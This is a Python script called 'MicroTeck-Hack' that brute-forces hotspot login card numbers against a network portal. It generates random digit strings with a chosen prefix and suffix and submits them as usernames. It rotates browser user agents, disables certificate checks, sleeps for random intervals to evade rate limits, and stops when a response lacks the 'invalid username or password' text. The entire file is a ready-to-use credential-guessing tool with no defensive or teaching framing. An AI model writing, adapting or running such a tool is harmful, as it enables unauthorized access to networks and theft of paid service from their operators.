import requests
import secrets
import time
import os
from datetime import datetime


GREEN = '\033[1;32m'
RED = '\033[1;31m'
BLUE = '\033[1;34m'
RESET = '\033[0m'


print(r'''
   _____    _____   _    _   _    _   ____  
  / ____|  / ____| | |  | | | |  | | |  _ \ 
 | |      | (___   | |__| | | |  | | | |_) |
 | |       \___ \  |  __  | | |  | | |  _ < 
 | |____   ____) | | |  | | | |__| | | |_) |
  \_____| |_____/  |_|  |_|  \____/  |____/ 
''')
print("MicroTeck-Hack - Developed by Eyad Alhattami")
print("Website: https://eyadcs.dev\n")


USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
    'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1'
]

def generate_random_number(length):

    return ''.join([str(secrets.randbelow(10)) for _ in range(length)])

def get_random_user_agent():
    return secrets.choice(USER_AGENTS)

def main():
    # Get user input
    url = input(f'{GREEN}Enter the URL of your network: {RESET}')
    os.system('cls' if os.name == 'nt' else 'clear')  # Clear screen for Windows and Unix-like systems

    num_length = int(input("Enter the number of digits in your card (e.g., 10): "))
    prefix = input("Enter the prefix (Leave empty if none): ")
    suffix = input("Enter the suffix (Leave empty if none): ")
    num_requests = int(input("Enter the number of requests to make (or -1 for infinite): "))
    min_delay = float(input("Enter the minimum delay between requests in seconds (e.g., 1): "))
    max_delay = float(input("Enter the maximum delay between requests in seconds (e.g., 5): "))

    prefix_length = len(prefix)
    suffix_length = len(suffix)
    random_length = num_length - prefix_length - suffix_length

    if random_length < 0:
        print(f"{RED}Error: Total length of prefix and suffix exceeds the specified total length.{RESET}")
        return

    session = requests.Session()

    for i in range(1, num_requests + 1) if num_requests != -1 else iter(int, 1):
        random_number = prefix + generate_random_number(random_length) + suffix
        params = {
            'username': random_number,
            'password': '',
            'var': 'callBack',
            'domain': '400K/900K'
        }

        headers = {
            'Accept': '*/*',
            'Accept-Language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
            'Connection': 'keep-alive',
            'Referer': 'http://a.com/index.html',
            'User-Agent': get_random_user_agent()
        }

        try:
            response = session.get(url, params=params, headers=headers, verify=False)
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            print(f"{BLUE}[{timestamp}] {GREEN}Trying number: {random_number}{RESET}")

            if "invalid username or password" not in response.text:
                print(f"{BLUE}[{timestamp}] {GREEN}Success! Valid number found: {random_number}{RESET}")
                print(f"{BLUE}[{timestamp}] {GREEN}Response: {response.text}{RESET}")
                break 

            print(f"{BLUE}[{timestamp}] {RED}Invalid number: {random_number}{RESET}")
            print("-" * 50) 
        except requests.exceptions.RequestException as e:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            print(f"{BLUE}[{timestamp}] {RED}Error with {random_number}: {e}{RESET}")
            print("-" * 50) 

        if num_requests != -1 and i >= num_requests:
            break

        delay = secrets.SystemRandom().uniform(min_delay, max_delay)
        time.sleep(delay)

if __name__ == "__main__":
    main()
